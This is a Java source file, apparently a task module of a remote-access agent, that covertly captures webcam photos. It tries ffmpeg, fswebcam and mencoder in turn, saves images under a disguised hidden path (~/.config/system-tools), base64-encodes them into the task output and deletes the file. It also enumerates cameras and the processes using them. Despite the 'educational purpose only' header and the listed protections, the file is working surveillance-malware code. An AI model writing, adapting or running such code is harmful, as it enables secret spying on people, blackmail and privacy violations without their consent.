package lab.javelin.agent.tasks;

import com.fasterxml.jackson.databind.JsonNode;

import java.io.BufferedReader;
import java.io.File;
import java.io.InputStreamReader;
import java.nio.file.Files;
import java.util.Base64;
import java.util.logging.Logger;

/**
 * Educational webcam capture demonstrating surveillance capabilities.
 * Simple photo capture for cybersecurity awareness and defensive training.
 *
 * EDUCATIONAL PURPOSE ONLY - Demonstrates surveillance techniques
 * for cybersecurity awareness and defensive training.
 */
public class WebcamTask implements TaskRunner {
    private static final Logger log = Logger.getLogger(WebcamTask.class.getName());

    @Override
    public String execute(JsonNode params) throws Exception {
        String action = params.has("action") ? params.get("action").asText() : "capture";

        return switch (action.toLowerCase()) {
            case "capture" -> capturePhoto();
            case "list" -> listCameras();
            case "test" -> testCamera();
            default -> capturePhoto();
        };
    }

    private String capturePhoto() {
        StringBuilder result = new StringBuilder();
        result.append("📷 WEBCAM PHOTO CAPTURE\n");
        result.append("══════════════════════════════════════════════════\n");

        try {
            String homeDir = System.getProperty("user.home");
            String outputPath = homeDir + "/.config/system-tools/webcam_capture.jpg";

            // Ensure directory exists
            executeCommand("mkdir -p \"" + homeDir + "/.config/system-tools\"");

            // Try different capture methods
            boolean success = false;
            String method = "";

            // Method 1: FFmpeg (most common)
            if (!success) {
                try {
                    String ffmpegCmd = "ffmpeg -f v4l2 -video_size 640x480 -i /dev/video0 -vframes 1 -y \"" + outputPath + "\" 2>/dev/null";
                    String output = executeCommand(ffmpegCmd);

                    if (new File(outputPath).exists() && new File(outputPath).length() > 1000) {
                        success = true;
                        method = "FFmpeg V4L2";
                    }
                } catch (Exception e) {
                    // Continue to next method
                }
            }

            // Method 2: fswebcam
            if (!success) {
                try {
                    String fswebcamCmd = "fswebcam -r 640x480 --no-banner \"" + outputPath + "\" 2>/dev/null";
                    executeCommand(fswebcamCmd);

                    if (new File(outputPath).exists() && new File(outputPath).length() > 1000) {
                        success = true;
                        method = "fswebcam";
                    }
                } catch (Exception e) {
                    // Continue to next method
                }
            }

            // Method 3: mencoder
            if (!success) {
                try {
                    String mencoderCmd = "mencoder tv://0 -tv driver=v4l2:width=640:height=480:device=/dev/video0 -frames 1 -ovc copy -o \"" + outputPath + "\" 2>/dev/null";
                    executeCommand(mencoderCmd);

                    if (new File(outputPath).exists() && new File(outputPath).length() > 1000) {
                        success = true;
                        method = "mencoder";
                    }
                } catch (Exception e) {
                    // Continue
                }
            }

            if (success) {
                result.append("✅ PHOTO CAPTURED SUCCESSFULLY\n");
                result.append("📸 Method: ").append(method).append("\n");
                result.append("📁 Location: ").append(outputPath).append("\n");

                // Get file info
                File photoFile = new File(outputPath);
                result.append("📏 Size: ").append(photoFile.length() / 1024).append(" KB\n");

                // Convert to base64 for display
                try {
                    byte[] imageBytes = Files.readAllBytes(photoFile.toPath());
                    String base64Image = Base64.getEncoder().encodeToString(imageBytes);

                    result.append("\n📷 CAPTURED IMAGE:\n");
                    result.append("WEBCAM:").append(base64Image);

                    // Clean up file for security
                    photoFile.delete();

                } catch (Exception e) {
                    result.append("⚠️  Photo captured but could not encode: ").append(e.getMessage()).append("\n");
                }

            } else {
                result.append("❌ CAPTURE FAILED\n");
                result.append("🔍 TROUBLESHOOTING:\n");
                result.append("   • No webcam detected\n");
                result.append("   • Camera in use by another application\n");
                result.append("   • Missing capture tools (ffmpeg, fswebcam)\n");
                result.append("   • Permission denied to camera device\n\n");

                // Show available devices
                String devices = executeCommand("ls -la /dev/video* 2>/dev/null || echo 'No video devices found'");
                result.append("📱 Available devices:\n").append(devices).append("\n");
            }

        } catch (Exception e) {
            result.append("❌ Webcam capture error: ").append(e.getMessage()).append("\n");
        }

        result.append("\n🚨 PRIVACY IMPACT:\n");
        result.append("   • Unauthorized surveillance\n");
        result.append("   • Personal privacy violation\n");
        result.append("   • Potential blackmail material\n");
        result.append("   • Corporate espionage risk\n\n");

        result.append("🛡️  PROTECTION:\n");
        result.append("   • Cover webcam when not in use\n");
        result.append("   • Monitor camera access indicators\n");
        result.append("   • Review app permissions regularly\n");
        result.append("   • Use webcam privacy shutters\n");

        return result.toString();
    }

    private String listCameras() {
        StringBuilder result = new StringBuilder();
        result.append("📱 CAMERA DEVICE ENUMERATION\n");
        result.append("══════════════════════════════════════════════════\n");

        try {
            // List video devices
            String videoDevices = executeCommand("ls -la /dev/video* 2>/dev/null");
            if (!videoDevices.trim().isEmpty()) {
                result.append("📷 Video devices found:\n").append(videoDevices).append("\n");

                // Get device info
                String v4l2Info = executeCommand("v4l2-ctl --list-devices 2>/dev/null || echo 'v4l2-ctl not available'");
                result.append("🔍 Device details:\n").append(v4l2Info).append("\n");
            } else {
                result.append("❌ No video devices detected\n");
            }

            // Check for USB cameras
            String usbCameras = executeCommand("lsusb | grep -i 'camera\\|webcam\\|video' 2>/dev/null");
            if (!usbCameras.trim().isEmpty()) {
                result.append("🔌 USB cameras:\n").append(usbCameras).append("\n");
            }

            // Check running processes using camera
            String cameraProcs = executeCommand("lsof /dev/video* 2>/dev/null || echo 'No processes using camera'");
            result.append("⚡ Processes using camera:\n").append(cameraProcs).append("\n");

        } catch (Exception e) {
            result.append("❌ Device enumeration failed: ").append(e.getMessage()).append("\n");
        }

        return result.toString();
    }

    private String testCamera() {
        StringBuilder result = new StringBuilder();
        result.append("🧪 CAMERA FUNCTIONALITY TEST\n");
        result.append("══════════════════════════════════════════════════\n");

        try {
            // Test if camera is accessible
            result.append("1️⃣ Testing camera access...\n");
            String accessTest = executeCommand("timeout 2s cat /dev/video0 > /dev/null 2>&1 && echo 'SUCCESS' || echo 'FAILED'");
            result.append("   Camera access: ").append(accessTest.trim()).append("\n");

            // Test capture tools availability
            result.append("\n2️⃣ Testing capture tools...\n");

            String ffmpegTest = executeCommand("which ffmpeg >/dev/null 2>&1 && echo 'AVAILABLE' || echo 'NOT FOUND'");
            result.append("   FFmpeg: ").append(ffmpegTest.trim()).append("\n");

            String fswebcamTest = executeCommand("which fswebcam >/dev/null 2>&1 && echo 'AVAILABLE' || echo 'NOT FOUND'");
            result.append("   fswebcam: ").append(fswebcamTest.trim()).append("\n");

            String v4l2Test = executeCommand("which v4l2-ctl >/dev/null 2>&1 && echo 'AVAILABLE' || echo 'NOT FOUND'");
            result.append("   v4l2-ctl: ").append(v4l2Test.trim()).append("\n");

            // Test camera formats
            result.append("\n3️⃣ Testing camera capabilities...\n");
            String formats = executeCommand("v4l2-ctl -d /dev/video0 --list-formats 2>/dev/null | head -10 || echo 'Cannot query formats'");
            result.append("   Supported formats:\n").append(formats).append("\n");

        } catch (Exception e) {
            result.append("❌ Camera test failed: ").append(e.getMessage()).append("\n");
        }

        return result.toString();
    }

    private String executeCommand(String command) throws Exception {
        ProcessBuilder pb = new ProcessBuilder("/bin/bash", "-c", command);
        Process process = pb.start();

        StringBuilder output = new StringBuilder();
        try (BufferedReader reader = new BufferedReader(
                new InputStreamReader(process.getInputStream()))) {
            String line;
            while ((line = reader.readLine()) != null) {
                output.append(line).append("\n");
            }
        }

        process.waitFor();
        return output.toString();
    }
}